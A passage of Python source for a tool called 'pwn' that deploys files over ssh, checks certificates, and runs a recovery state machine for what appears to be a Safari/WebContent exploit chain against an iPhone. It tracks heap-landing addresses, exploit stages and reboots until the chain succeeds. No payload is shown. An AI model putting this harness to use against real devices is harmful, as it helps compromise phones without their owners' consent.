        mk = ["ssh", host, "mkdir -p %s" % shlex.quote(parent)]
        commands.append(mk)
        rc_mk, _o, _e = runner(mk)
        # backup if present (cp fails harmlessly when absent)
        bk = ["ssh", host, "if [ -f %s ]; then cp -p %s %s; fi"
              % (shlex.quote(target_rel), shlex.quote(target_rel),
                 shlex.quote(backup_rel))]
        commands.append(bk)
        rc_bk, _o, _e = runner(bk)
        tmp_rel = target_rel + ".tmp." + str(os.getpid())
        scp = ["scp", os.path.join(local_root, rel),
               "%s:%s" % (host, tmp_rel)]
        commands.append(scp)
        rc_scp, _o, e_scp = runner(scp)
        if rc_scp != 0:
            failed.append({"file": rel, "reason": "scp rc=%s %s"
                           % (rc_scp, (e_scp or "").strip()[:160])})
            continue
        mv = ["ssh", host, "mv %s %s" % (shlex.quote(tmp_rel),
                                         shlex.quote(target_rel))]
        commands.append(mv)
        rc_mv, _o, e_mv = runner(mv)
        if rc_mv != 0:
            failed.append({"file": rel, "reason": "mv rc=%s %s"
                           % (rc_mv, (e_mv or "").strip()[:160])})
            continue
        ver = ["ssh", host, "shasum -a 256 -- %s" % shlex.quote(target_rel)]
        commands.append(ver)
        rc_v, out_v, err_v = runner(ver)
        got = parse_hash_output(out_v)
        got_hex = next(iter(got.values()), "")
        if rc_v != 0 or got_hex != local[rel]:
            failed.append({"file": rel, "reason": "sha256 mismatch",
                           "expected": local[rel], "got": got_hex})
            # restore the backup if one was made
            rest = ["ssh", host, "if [ -f %s ]; then cp -p %s %s; fi"
                    % (shlex.quote(backup_rel), shlex.quote(backup_rel),
                       shlex.quote(target_rel))]
            commands.append(rest)
            runner(rest)
            continue
        deployed.append({"file": rel, "sha256": local[rel],
                         "backup": backup_rel, "ok": True})
    result["deployed"] = deployed
    result["failed"] = failed
    result["precheck_ok"] = bool(cmp_res["ok"])
    result["ok"] = (not failed) if deploy else bool(cmp_res["ok"])
    return result


def check_cert_provisioning(cert_path, key_path, host="air.local"):
    """Provisioning check: key exists/mode 600, cert exists and SAN matches.

    Never reads or prints the private key bytes.
    """
    out = {"ok": False, "host": host, "checks": {}, "cert": cert_path,
           "key": key_path}
    checks = {}
    checks["key_exists"] = bool(key_path and os.path.isfile(key_path))
    if checks["key_exists"]:
        try:
            mode = stat.S_IMODE(os.stat(key_path).st_mode)
            checks["key_mode_600"] = (mode == 0o600)
        except OSError:
            checks["key_mode_600"] = False
    else:
        checks["key_mode_600"] = False
    checks["cert_exists"] = bool(cert_path and os.path.isfile(cert_path))
    checks["cert_san_ok"] = False
    if checks["cert_exists"]:
        try:
            import ssl as _ssl
            dec = _ssl._ssl._test_decode_cert(cert_path)
            checks["cert_san_ok"] = cert_matches_host(dec, host)
        except Exception:
            # openssl fallback for SAN text
            try:
                p = subprocess.run(["openssl", "x509", "-in", cert_path,
                                    "-noout", "-text"], capture_output=True,
                                   text=True, timeout=10)
                txt = (p.stdout or "")
                m = re.search(r"DNS:([^,\s]+)", txt)
                checks["cert_san_ok"] = bool(
                    m and (m.group(1).lower() == host.lower()
                           or m.group(1).lower() == "*." + host.lower()))
            except Exception:
                checks["cert_san_ok"] = False
    out["checks"] = checks
    out["ok"] = all(checks.values())
    return out


def cmd_deploy_check(fg, argv):
    p = argparse.ArgumentParser(
        prog="pwn deploy-check",
        description="Air-safe read-only hash check (source deployment is "
                    "git-only; --deploy legacy backup+copy is deprecated; "
                    "never restarts server or reloads a held page)")
    p.add_argument("--host", default=os.environ.get("W18_AIR_HOST") or "air")
    p.add_argument("--remote-root",
                   default=os.environ.get("W18_AIR_ROOT")
                   or "ios/sl0pra1n")
    p.add_argument("--local-root", default=getattr(fg, "ROOT", None))
    p.add_argument("--deploy", action="store_true",
                   help="legacy backup + copy + sha256-verify fallback "
                        "(deprecated; deploy source via git push/fetch)")
    p.add_argument("--dry-run", action="store_true",
                   help="print the deploy plan without running commands")
    p.add_argument("--cert", default=os.environ.get("W18_CERT"))
    p.add_argument("--key", default=os.environ.get("W18_KEY"))
    p.add_argument("--hostname", default="air.local")
    p.add_argument("--json", action="store_true")
    ns = p.parse_args(argv)
    if ns.cert or ns.key:
        res = check_cert_provisioning(ns.cert, ns.key, ns.hostname)
        print(json.dumps(res, sort_keys=True))
        return 0 if res.get("ok") else 1
    res = deploy_check(ns.host, ns.remote_root, ns.local_root,
                       deploy=ns.deploy, dry_run=ns.dry_run)
    if ns.json:
        print(json.dumps(res, sort_keys=True))
    else:
        print("DEPLOY-CHECK ok=%s checked=%s missing=%s mismatch=%s"
              % (res.get("ok"), res.get("checked"),
                 ",".join(res.get("missing") or []) or "-",
                 ",".join(res.get("mismatch") or []) or "-"))
        if res.get("error"):
            print("error:", res["error"])
        for item in res.get("deployed") or []:
            print("deployed:", item.get("file"), item.get("sha256"))
        for item in res.get("failed") or []:
            print("FAILED:", item)
    return 0 if res.get("ok") else 1


# --------------------------------------------------------- recovery loop
def _ropt(ns, name, default=None):
    v = getattr(ns, name, None)
    return default if v is None else v


def _is_zero_d(s):
    s = str(s if s is not None else "").strip()
    if not s:
        return False
    try:
        return int(s, 0) == 0
    except ValueError:
        return s.lower() in ("0x0", "0")


def _hex_int(s):
    s = str(s if s is not None else "").strip()
    if not s:
        return None
    try:
        return int(s, 0)
    except ValueError:
        return None


# Keep in sync with the page's DNEAR geometry gate.  A far-below-A low-band
# Node* is safe (its D+0x48..0x5d plant burst does not overlap the carrier
# chunk [A, A+0x1a0)); only a landing within this band around A is rejected.
D_OVERLAP_MARGIN = 0x1000

# Landing/geometry failures do not measure the boot draw: a full-roll landing
# miss on a GOOD-locked boot must not spend a probeD revalidation cycle or
# degrade the lock.  Only independent probeD evidence may change the lock.
LANDING_MISS_VERDICTS = frozenset((
    "D_ZERO", "D_HIGH", "D_HIGH_PROBE", "D_BAD", "A_PHASE_DIE"))
# Full-chain verdicts that can mean a bad TZone draw (as opposed to a pure
# reload/wedge/infra failure).  N consecutive misses reboot the iPhone
# (unbounded by default); no probeD is run in recovery.
DRAW_MISS_VERDICTS = LANDING_MISS_VERDICTS | frozenset(("STAGE_BAD",))
DEFAULT_BOOT_MISS_PROBE_AFTER = 3
# D=0x0 grace/reload before counting a draw miss (same URL).
DEFAULT_D_ZERO_GRACE_S = 30.0
DEFAULT_D_ZERO_RELOADS = 1
# Bound on the recent global beacon window used for success recognition.
GLOBAL_BEACON_TAIL_BYTES = 4 * 1024 * 1024


def _is_high_d(s):
    """True for a nonzero D outside the normal low heap band (< 8 GiB).

    Normal reclaim D values on Air are ~0x10.../0x11... (< 0x200000000);
    the historical 0x74... high-band Node* geometry reloads after t4 12/13
    times, so fail fast and retry instead of waiting out a pool rebuild.
    """
    v = _hex_int(s)
    return v is not None and v >= 0x200000000


def _is_false(v):
    if v is False:
        return True
    if v is True or v is None:
        return False
    return str(v).strip().lower() in ("false", "0", "no")


def _stage_boot_class(uc1, pe):
    if uc1 is None or pe is None:
        return ""
    if uc1 and pe:
        return "good"
    if uc1 or pe:
        return "bad(bucket)"
    return "bad(no-class)"


def _redact(value):
    """Redact device IDs / private IPs from anomaly bundle copies."""
    if isinstance(value, dict):
        out = {}
        for k, v in value.items():
            if str(k).lower() in ("udid", "device_id", "serial", "ip",
                                  "client_ip", "key", "private_key"):
                out[k] = "<redacted>"
            else:
                out[k] = _redact(v)
        return out
    if isinstance(value, list):
        return [_redact(v) for v in value]
    if isinstance(value, str):
        s = re.sub(r"\b0000[0-9A-Fa-f]{4}-[0-9A-Fa-f]{16}\b", "<redacted>",
                   value)
        s = re.sub(r"(?<![\d.])(?:10\.\d{1,3}\.\d{1,3}\.\d{1,3}|"
                   r"172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|"
                   r"192\.168\.\d{1,3}\.\d{1,3}|"
                   r"169\.254\.\d{1,3}\.\d{1,3})(?![\d.])", "<redacted>", s)
        return s
    return value


def _rec_extra(rec, exclude=()):
    """Rec fields safe to splat as _state_doc keyword extras."""
    skip = set(("state", "verdict", "at", "v", "locked_boot",
                "attach_server", "max_passes", "last_pass", "exit_code"))
    skip.update(exclude)
    return {k: v for k, v in (rec or {}).items() if k not in skip}


class RecoveryRunner(object):
    """Checked-in recovery pass state machine.

    The default CLI starts its own in-process HTTPS listener and runs this
    state machine against it; explicit --attach-server/W18_BASE_URL keeps the
    old external attach mode (no local listener).  In integrated mode a
    HOLD_OK keeps the listener and hold live until interrupted (or the bounded
    --hold-for test/smoke window).

    States: OPEN -> POOL1 -> (NOFAKE -> FQ_RESTORE -> POOL2) -> GATES ->
    HOLD_PROOF.  Verdicts and exact exit codes are in VERDICT_EXIT.
    """

    def __init__(self, cfg, sink, opts, deps=None):
        self.cfg = cfg
        self.sink = sink
        self.opts = opts
        self.deps = deps or {}
        self.now = self.deps.get("now_fn") or time.time
        self.sleep = self.deps.get("sleep_fn") or asyncio.sleep
        self.attach_base = str(
            _ropt(opts, "attach_base", "")
            or _ropt(opts, "attach_server", "")
            or getattr(cfg, "attach_server", "")
            or os.environ.get("W18_BASE_URL") or "").strip().rstrip("/")
        self.attach_derived = bool(_ropt(opts, "attach_derived", False))
        self.attach_expected_host = str(
            _ropt(opts, "attach_expected_host", "") or "").strip().lower() \
            .rstrip(".")
        self.attach_derive_error = str(
            _ropt(opts, "attach_derive_error", "") or "")
        self.attach_explicit = bool(_ropt(opts, "attach_explicit", False))
        if (not self.attach_base
                and not bool(_ropt(opts, "verify_only", False))
                and not self.attach_derive_error):
            derived = derive_attach_base(
                cfg, _ropt(opts, "port", None),
                _ropt(opts, "boringfail_suffix", None))
            if derived:
                self.attach_base = derived
                self.attach_derived = True
                parsed = parse_attach_base(derived) or {}
                if not self.attach_expected_host:
                    self.attach_expected_host = str(
                        parsed.get("host") or "").strip().lower().rstrip(".")
                try:
                    cfg.attach_server = derived
                    cfg.base_url = derived
                except Exception:
                    pass
            else:
                self.attach_derived = True
                self.attach_derive_error = (
                    "no usable local USB link-local IPv4 / valid boringfail "
                    "suffix")
        if (self.attach_derived and self.attach_base
                and not self.attach_expected_host):
            parsed = parse_attach_base(self.attach_base) or {}
            self.attach_expected_host = str(
                parsed.get("host") or "").strip().lower().rstrip(".")
        self.data = cfg.data
        self.state_dir = cfg.state
        self.runs = cfg.runs
        self.bk = self.deps.get("bk")
        self.probe_history = []
        self.last_probe = None
        self.boot_gate_probe = None
        self.pass_records = []
        self.events = []
        self.locked_boot = ""
        self.lock_state = {}
        self.poll_s = float(_ropt(opts, "poll_s", 3.0))
        self.no_pool_s = float(_ropt(opts, "no_pool_s", 150.0))
        self.load1_s = float(_ropt(opts, "load1_s", 620.0))
        self.fired_s = float(_ropt(opts, "fired_s", 900.0))
        self.restore_s = float(_ropt(opts, "restore_s", 720.0))
        self.early_death_s = float(_ropt(opts, "early_death_s", 15.0))
        self.s1built_pool_grace_s = float(
            _ropt(opts, "s1built_pool_grace_s", 60.0))
        self.no_progress_s = float(_ropt(opts, "no_progress_s", 300.0))
        self.pass_timeout_s = float(_ropt(opts, "pass_timeout_s", 1800.0))
        self.proof_timeout_s = float(_ropt(opts, "proof_timeout_s", 120.0))
        self.d_zero_grace_s = float(_ropt(opts, "d_zero_grace_s",
                                          DEFAULT_D_ZERO_GRACE_S))
        self.d_zero_reloads = int(_ropt(opts, "d_zero_reloads",
                                        DEFAULT_D_ZERO_RELOADS))
        self.backoff_s = float(_ropt(opts, "backoff_s", 5.0))
        self.boot_check_s = float(_ropt(opts, "boot_check_s", 30.0))
        self.active_window_s = float(_ropt(opts, "active_window_s", 1800.0))
        self.pre_open_settle_s = float(
            _ropt(opts, "pre_open_settle_s", 3.0))
        # Default is unbounded (0); positive --max-passes N is a hard bound.
        self.max_passes = int(_ropt(opts, "max_passes", 0))
        # User-approved geometry reroll: after this many full-roll landings on
        # a GOOD-locked boot with zero normal D>A and zero HOLD_OK, degrade the
        # lock and re-enter the boot gate for an iPhone-only reroll.
        self.geometry_reroll_after = int(_ropt(opts, "geometry_reroll_after",
                                               12))
        self.boot_miss_probe_after = int(_ropt(
            opts, "boot_miss_probe_after", DEFAULT_BOOT_MISS_PROBE_AFTER))
        rr_max = _ropt(opts, "reroll_max", None)
        # Default is UNBOUNDED (None or 0): overnight runs keep rebooting
        # until a full chain succeeds.  A positive --reroll-max is an opt-in
        # bound only.
        self.max_boot_reboots = 0 if rr_max is None else int(rr_max)
        self.consecutive_boot_misses = 0
        self.boot_reboots = 0
        self._geo_stats = None
        # Integrated mode: after HOLD_OK keep serving/holding until stop.
        self.hold_after_ok = bool(_ropt(opts, "hold_after_ok",
                                        _ropt(opts, "hold_ok", False)))
        try:
            self.hold_for_s = max(0.0, float(
                _ropt(opts, "hold_for", _ropt(opts, "serve_for", 0.0)) or 0))
        except (TypeError, ValueError):
            self.hold_for_s = 0.0
        self.holding = False
        self.last_verdict = ""
        # Live hold watchdog reuses the pass tail/tracker so a post-HOLD_OK
        # reload or nofake is detected without touching the held page.
        self._hold_tail = None
        self._hold_page_pt = None
        self._hold_page_base = None

    async def _hold_wait(self, dt):
        """Wait dt on the runner clock, waking early only on stop_event."""
        stop = self.deps.get("stop_event")
        if stop is None:
            await self.sleep(dt)
            return False
        waiter = asyncio.ensure_future(stop.wait())
        sleeper = asyncio.ensure_future(self.sleep(dt))
        done, pending = await asyncio.wait(
            {waiter, sleeper}, return_when=asyncio.FIRST_COMPLETED)
        for t in pending:
            t.cancel()
        if pending:
            await asyncio.gather(*pending, return_exceptions=True)
        return waiter in done and stop.is_set()

    async def _hold_live(self, rec):
        """Keep the integrated listener and held page live after HOLD_OK.

        Watch the held page read-only (beacon tail + page-reload tracker).
        If the page reloads or ends nofake after HOLD_OK, clear the stale
        marker and return True so the unbounded runner resumes recovery
        instead of sitting on a dead 'hold' forever.
        """
        self.holding = True
        stop = self.deps.get("stop_event")
        tail = self._hold_tail
        pt = self._hold_page_pt
        base = self._hold_page_base or (0, 0, 0, None)
        base_gets = int(base[0] or 0)
        base_reloads = int(base[1] or 0)
        base_opens = int(base[2]) if len(base) > 2 else 0
        base_epoch = base[3] if len(base) > 3 else None
        try:
            watch_s = max(0.01, float(_ropt(self.opts, "hold_watch_s", 5.0)))
        except (TypeError, ValueError):
            watch_s = 5.0
        state_path = os.path.join(self.state_dir, RECOVERY_STATE_NAME)
        marker_path = hold_marker_path(self.data)
        self._log("RECOVER", "HOLD_OK state=%s marker=%s server=%s "
                  "-- live hold active, listener still serving; Ctrl-C to "
                  "stop; live watchdog every %.1fs"
                  % (state_path, marker_path, self.attach_base, watch_s))
        t0 = self.now()
        lost_reason = ""
        try:
            while True:
                if stop is not None and stop.is_set():
                    break
                if self.hold_for_s > 0 and \
                        (self.now() - t0) >= self.hold_for_s:
                    break
                if tail is not None:
                    try:
                        evs = tail.read()
                    except Exception:
                        evs = []
                    for ev in evs:
                        st = ev.get("stage") or ""
                        if st in HOLD_LOSS_STAGES:
                            lost_reason = "post-hold beacon %s" % st
                            break
                    if lost_reason:
                        break
                if pt is not None:
                    try:
                        sample = pt.sample(now=self.now())
                        gets = int(sample.get("page_gets") or 0)
                        reloads = int(sample.get("reloads") or 0)
                        opens = int(sample.get("opens") or 0)
                        ep = sample.get("epoch")
                        viol = sample.get("clean_start_violations") or []
                        if (viol or gets > base_gets
                                or reloads > base_reloads
                                or (base_epoch is not None
                                    and ep != base_epoch)):
                            lost_reason = (
                                "post-hold page reload (gets %d->%d, "
                                "reloads %d->%d, opens %d->%d, "
                                "violations=%d)"
                                % (base_gets, gets, base_reloads, reloads,
                                   base_opens, opens, len(viol)))
                            break
                    except Exception:
                        pass
                dt = watch_s
                if self.hold_for_s > 0:
                    rem = self.hold_for_s - (self.now() - t0)
                    if rem <= 0:
                        break
                    dt = min(dt, max(0.01, rem))
                if await self._hold_wait(dt):
                    break
        finally:
            self.holding = False
        if lost_reason:
            hold_remove_marker(self.data)
            self._log("WARN", "HOLD_LOST reason=%s -- stale marker "
                      "cleared; resuming recovery" % lost_reason)
            self._write_state(self._state_doc(
                "HOLD_LOST", "HOLD_LOST",
                url=rec.get("url") or "",
                boot=rec.get("boot") or self.locked_boot,
                proof=rec.get("proof"), detail=lost_reason,
                pass_no=rec.get("pass", 0)))
            return True
        self._log("RECOVER", "HOLD_OK hold ended elapsed=%.1fs "
                  "-- shutting down integrated listener cleanly"
                  % max(0.0, self.now() - t0))
        return False

    def _bk_get(self):
        if self.bk is None:
            import pwn_backend_air
            self.bk = pwn_backend_air.AirBackend(self.cfg, self.sink)
        return self.bk

    def _clean_start_seam(self):
        """The test seam for clean start: fq_fn/prepare_fn/clean_start_fn.

        Any provided stub MUST return the structured clean-start contract
        (dict with ok=True, verified=True and a non-None epoch); a legacy
        bool/tuple is rejected fail-closed, never treated as FQ success.
        """
        return (self.deps.get("clean_start_fn")
                or self.deps.get("fq_fn")
                or self.deps.get("prepare_fn"))

    async def _clean_start(self, run_dir, released=False):
        """Verified clean start -> epoch, fail-closed on any unverified path."""
        marker = hold_read_marker(self.data)
        if marker:
            return {"ok": False, "verified": False,
                    "verdict": "HOLD_REFUSED", "held": True, "epoch": None,
                    "detail": "valid hold marker exists; %s"
                              % HOLD_CLEAR_HINT}
        fn = self._clean_start_seam()
        try:
            if fn is not None:
                r = fn(run_dir)
                if hasattr(r, "__await__"):
                    r = await r
            else:
                bk = self._bk_get()
                if hasattr(bk, "bk_clean_start"):
                    r = bk.bk_clean_start(run=run_dir,
                                          hold_released=released)
                    if hasattr(r, "__await__"):
                        r = await r
                elif hasattr(bk, "bk_fresh"):
                    r = await bk.bk_fresh(run_dir)
                else:
                    r = None
        except Exception as exc:
            return {"ok": False, "verified": False,
                    "verdict": "FQ_FAIL", "epoch": None,
                    "detail": repr(exc)[:200]}
        if not isinstance(r, dict):
            return {"ok": False, "verified": False,
                    "verdict": "FQ_UNVERIFIED", "epoch": None,
                    "detail": "clean-start contract requires dict with "
                              "verified=true + epoch (got %s)"
                              % type(r).__name__}
        if r.get("held") or r.get("verdict") == "HOLD_REFUSED":
            r = dict(r)
            r.update({"ok": False, "verified": False,
                      "verdict": "HOLD_REFUSED", "held": True})
            return r
        if not (r.get("verified") is True and r.get("ok") is True
                and r.get("epoch") is not None):
            r = dict(r)
            r.setdefault("ok", False)
            r["verified"] = False
            r.setdefault("verdict", "FQ_UNVERIFIED")
            if r.get("verdict") in ("FQ_SKIP_UNVERIFIED", "VERIFIED", ""):
                r["verdict"] = "FQ_UNVERIFIED"
            r.setdefault("detail", "clean start unverified (%s)"
                         % r.get("verdict"))
            return r
        r = dict(r)
        if not r.get("fq_published"):
            try:
                import server as _server
                _server.publish_fq_event(
                    self.data, r.get("epoch"),
                    safari_pids=r.get("safari_pids") or [],
                    webcontent_pids=r.get("webcontent_pids") or [],
                    verified=True, now=self.now(),
                    source="recovery_clean_start")
            except Exception:
                pass
            r["fq_published"] = True
        self._current_epoch = r.get("epoch")
        return r

    def _open_verified(self, opened):
        """Require the gate contract on an open result (fail closed)."""
        if not isinstance(opened, dict) or not opened.get("ok"):
            return False
        if opened.get("fq_required"):
            return False
        if "verified" in opened and not opened.get("verified"):
            return False
        v = str(opened.get("verdict") or "").upper()
        if v and v not in ("VERIFIED", "OK"):
            return False
        return True

    async def _marker_reconcile(self, marker):
        """Strong-death reconciliation for a stale structured hold marker."""
        if not isinstance(marker, dict) or marker.get("epoch") is None:
            return {"action": "block",
                    "reason": "marker-missing-verified-epoch"}
        wc_text = None
        wc_fn = self.deps.get("wc_fn")
        try:
            if wc_fn is not None:
                wc_text = wc_fn()
                if hasattr(wc_text, "__await__"):
                    wc_text = await wc_text
            else:
                bk = self._bk_get()
                if hasattr(bk, "bk_wc_zero_verified"):
                    z = await bk.bk_wc_zero_verified()
                    if z is None:
                        return {"action": "block",
                                "reason": "wc-evidence-unreadable"}
                    wc_text = "" if z else '{"pid":"1"}'
                elif hasattr(bk, "bk_wc_dump"):
                    wc_text = await bk.bk_wc_dump()
        except Exception as exc:
            return {"action": "block",
                    "reason": "wc-evidence-error: %r" % (exc,)}
        return hold_reconcile_marker(
            self.data, marker, wc_pids=wc_text, now=self.now())

    async def _single_tab_check(self):
        bk = self._bk_get()
        fn = getattr(bk, "bk_single_tab_check", None)
        if fn is None:
            return {"ok": True, "skipped": True}
        try:
            r = fn()
            if hasattr(r, "__await__"):
                r = await r
            return r if isinstance(r, dict) else {"ok": bool(r)}
        except Exception as exc:
            return {"ok": False, "detail": repr(exc)[:160]}

    async def _live_chain_check(self, url=""):
        """Read-only proof integrity check: live WebContent + chain tab."""
        bk = self._bk_get()
        fn = getattr(bk, "bk_live_chain_check", None)
        if fn is None:
            return {"ok": True, "skipped": True,
                    "detail": "backend has no live chain check"}
        try:
            try:
                r = fn(url=url)
            except TypeError:
                r = fn(url)
            if hasattr(r, "__await__"):
                r = await r
            return r if isinstance(r, dict) else {"ok": bool(r)}
        except Exception as exc:
            return {"ok": False, "detail": repr(exc)[:160]}

    async def _snapshot_crash(self, run_dir, label):
        """Crash baseline snapshot after verified FQ / verified open."""
        bk = self._bk_get()
        if not hasattr(bk, "bk_crash_ls"):
            return ""
        path = os.path.join(run_dir, "crash-%s.txt" % label)
        try:
            await bk.bk_crash_ls(path)
            # Baseline snapshots after verified FQ and after verified open:
            # old/clean-start crash churn is not charged to this pass.
            self._crash_baseline_path = path
            return path
        except Exception:
            return ""

    def _log(self, kind, msg):
        try:
            self.sink.emit(kind, msg, 0)
        except Exception:
            pass
        self.events.append("%s %s %s" % (
            time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime(self.now())),
            kind, msg))

    def _announce_chain_complete(self, proof, why=""):
        level = (proof or {}).get("verified_level") or "script-verified"
        # ASCII-only banner: screen sessions started under LC_CTYPE=C can
        # display UTF-8 emoji/em-dash as a missing-glyph box.
        self._log(
            "HOLD",
            "*** CHAIN COMPLETED *** device is ready. You may now interact "
            "with it. Keep this page/process open; it will stay held and "
            "can auto-recover if it crashes. (%s%s)"
            % (level, (", " + why) if why else ""))

    def _state_doc(self, phase, verdict="", **extra):
        doc = {
            "v": 1, "state": phase, "verdict": verdict,
            "url": extra.get("url", ""),
            "boot": extra.get("boot", ""),
            "locked_boot": self.locked_boot,
            "attach_server": self.attach_base,
            "pass": extra.get("pass_no", extra.get("pass", 0)),
            "max_passes": self.max_passes,
            "at": time.strftime("%Y-%m-%dT%H:%M:%SZ",
                                time.gmtime(self.now())),
            "proof": extra.get("proof"),
            "last_pass": (self.pass_records[-1]
                          if self.pass_records else None),
            "exit_code": extra.get("exit_code"),
            "probeD": (self.last_probe or {}).get("D", ""),
            "probe": self.last_probe,
            "boot_probe": self.boot_gate_probe,
            "probe_history": list(self.probe_history[-8:]),
            "lock_state": dict(self.lock_state or {}),
        }
        doc.update({k: v for k, v in extra.items()
                    if k not in doc})
        return doc

    def _write_state(self, doc):
        try:
            os.makedirs(self.state_dir, exist_ok=True)
            path = os.path.join(self.state_dir, RECOVERY_STATE_NAME)
            tmp = path + ".tmp"
            with open(tmp, "w", encoding="utf-8") as fh:
                json.dump(doc, fh, sort_keys=True, indent=2)
            os.replace(tmp, path)
        except OSError:
            pass

    def _append_pass(self, rec):
        try:
            os.makedirs(self.state_dir, exist_ok=True)
            with open(os.path.join(self.state_dir, RECOVERY_PASSES_NAME),
                      "a", encoding="utf-8") as fh:
                fh.write(json.dumps(rec, sort_keys=True) + "\n")
        except OSError:
            pass

    def _write_anomaly(self, rec, rows, lock_doc, health):
        try:
            at = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime(self.now()))
            d = os.path.join(self.state_dir, "anomalies",
                             "%s-pass-%s" % (at, rec.get("pass", "?")))
            os.makedirs(d, exist_ok=True)
            files = {
                "state.json": self._state_doc(
                    "ANOMALY", rec.get("verdict", ""),
                    **_rec_extra(rec)),
                "pass.json": rec,
                "proof.json": rec.get("proof") or {},
                "probe.json": rec.get("probe") or self.last_probe or {},
                "lock.json": lock_doc or {},
                "status.json": health or {},
                "crash.json": rec.get("crash") or {},
                "last_beacons.txt": "\n".join(
                    (ev.get("raw") or "") for ev in rows[-80:]),
            }
            for name, content in files.items():
                p = os.path.join(d, name)
                with open(p, "w", encoding="utf-8") as fh:
                    if isinstance(content, str):
                        fh.write(_redact(content))
                    else:
                        json.dump(_redact(content), fh, sort_keys=True,
                                  indent=2)
            return d
        except OSError:
            return ""

    async def _boot_id(self):
        fn = self.deps.get("boot_id_fn")
        if fn is not None:
            try:
                r = fn()
                if hasattr(r, "__await__"):
                    r = await r
                return str(r or "")
            except Exception:
                return ""
        try:
            return await self._bk_get().bk_boot_id()
        except Exception:
            return ""

    async def _boot_gate(self):
        """Full-chain-first boot preparation (no probeD gate).

        Recovery always runs the full chain; the old probe-first gate
        (confirm-2/settle/reroll loop) is removed.  This method only keeps
        the held-page refusal, reads the boot session/lock, and pins
        self.locked_boot for pass drift checks.  probeD remains available as
        an explicit tool (preflight/reroll) outside recovery.
        """
        import pwn_reroll as rr
        marker = hold_read_marker(self.data)
        if marker or self.holding:
            why = ("valid hold marker" if marker else "held page")
            self._log("ERR", "REFUSING boot gate: %s exists "
                      "-- never probe/reload a held page" % why)
            return EXIT_ERROR
        boot = await self._boot_id()
        self.lock_state = rr.boot_lock_state(self.cfg, boot)
        if self.lock_state.get("state") == "locked-unreadable":
            self._log("WARN", "BOOT-MISMATCH %s" % self.lock_state.get("reason"))
            return EXIT_BOOT_MISMATCH
        if not boot:
            self._log("WARN", "BOOT-MISMATCH current BootSessionID unreadable")
            return EXIT_BOOT_MISMATCH
        self.locked_boot = boot
        self._log("BOOT", "boot gate: full-chain-first (no probeD gate) "
                  "boot=%s lock=%s"
                  % (boot, self.lock_state.get("state") or "none"))
        return None

    def _new_pass_state(self, now):
        return {
            "stages": [], "counts": {}, "D": "", "d_zero": False,
            "d_zero_at": None, "d_zero_grace_until": None,
            "d_zero_reloads": 0, "d_zero_reopened": False,
            "recover_reloads": 0, "ignore_trigger_reload": False,
            "d_high": False, "d_bad": False, "D_bad_why": None,
            "hdprobe_mode": False, "hdprobe_seen": False, "hdprobe": None,
            "a_die": None, "a_die_detail": None,
            "reopen_at": None, "reopen_base_gets": 0,
            "reopen_grace_s": 3.0, "reopen_locked": False,
            "gates": {"install": False, "selftest": False, "phasec": False},
            "gates_failed": False, "fired": False, "saw_pool": False,
            "nofake_stage": 0, "done_nofake": 0, "nofake_seen": False,
            "fq_done": False, "fq_t": 0.0, "fq_fail": False,
            "fq_nofake_base": 0, "fq_stage_base": 0,
            "fq_gets_base": 0, "fq_reloads_base": 0,
            "page_gets": 0, "page_reloads": 0,
            "s1built_at": None, "setup": False, "done_other_err": False,
            "last_event_t": now, "state": "OPEN", "held": False,
            "gates_t": None,
            "uc1": None, "pe": None, "stage_class": "",
            "stage_bad": "", "bad_evidence": [],
        }

    def _ingest(self, ps, events, now):
        import pwn_preflight as pf

        def bad(label):
            if label and label not in ps["bad_evidence"]:
                ps["bad_evidence"].append(label)

        for ev in events:
            st = ev.get("stage") or ""
            p = ev.get("payload") or {}
            txt = ev.get("text") or ""
            ps["stages"].append(st)
            ps["counts"][st] = ps["counts"].get(st, 0) + 1
            ps["last_event_t"] = now
            if st == "D":
                ps["D"] = str(p.get("D") or p.get("d") or "")
                ps["D_A"] = str(p.get("A") or "")
                dv = _hex_int(ps["D"])
                av = _hex_int(p.get("A"))
                if _is_zero_d(ps["D"]):
                    ps["d_zero"] = True
                    bad("D=0x0")
                else:
                    # a later nonzero D on a reloaded/self-rescued page clears
                    # the dead-landing state
                    ps["d_zero"] = False
                    ps["d_zero_grace_until"] = None
                    if _is_high_d(ps["D"]):
                        ps["d_high"] = True
                    elif (dv is not None and av is not None
                            and abs(dv - av) < D_OVERLAP_MARGIN):
                        ps["d_bad"] = True
                        ps["D_A"] = str(p.get("A") or "")
            elif st == "Dbad":
                ps["d_bad"] = True
                if p.get("D"):
                    ps["D"] = str(p.get("D"))
                if p.get("A"):
                    ps["D_A"] = str(p.get("A"))
                if p.get("why"):
                    ps["D_bad_why"] = str(p.get("why"))
            elif st == "hdprobe":
                ps["hdprobe_seen"] = True
                ps["hdprobe"] = p if isinstance(p, dict) else {}
            elif st == "cont/die":
                if isinstance(p, dict):
                    ps["a_die"] = str(p.get("why") or txt or "?")
                    ps["a_die_detail"] = p
                    if not ps.get("D") and p.get("D"):
                        ps["D"] = str(p.get("D"))
                    if not ps.get("D_A") and p.get("A"):
                        ps["D_A"] = str(p.get("A"))
                else:
                    ps["a_die"] = txt or "?"
                    ps["a_die_detail"] = {}
            elif st in ("stage/uc1", "stage/pe"):
                name = "uc1" if st.endswith("/uc1") else "pe"
                hit = pf.stage_probe_hit(ev, name)
                if hit is not None:
                    ps[name] = bool(hit)
                cls = _stage_boot_class(ps.get("uc1"), ps.get("pe"))
                ps["stage_class"] = cls
                if cls in ("bad(bucket)", "bad(no-class)"):
                    ps["stage_bad"] = cls
                    bad("stage:" + cls)
            elif st == "pl/install":
                if _true(p.get("ret")):
                    ps["gates"]["install"] = True
                elif _is_false(p.get("ret")):
                    ps["gates_failed"] = True
                    bad("gate:install")
            elif st == "pl/selftest":
                if _true(p.get("ok")):
                    ps["gates"]["selftest"] = True
                elif _is_false(p.get("ok")):
                    ps["gates_failed"] = True
                    bad("gate:selftest")
            elif st == "pl/phasec":
                if _true(p.get("ok")):
                    ps["gates"]["phasec"] = True
                elif _is_false(p.get("ok")):
                    ps["gates_failed"] = True
                    bad("gate:phasec")
            elif st == "veto":
                ps["gates_failed"] = True
                bad("veto")
            elif st == "aftrigger":
                if _true(p.get("fired")):
                    ps["fired"] = True
                    ps["held"] = True
            elif st == "pool":
                ps["saw_pool"] = True
            elif st == "nofake":
                ps["nofake_stage"] += 1
                ps["nofake_seen"] = True
            elif st == "done":
                if "no-fake" in txt:
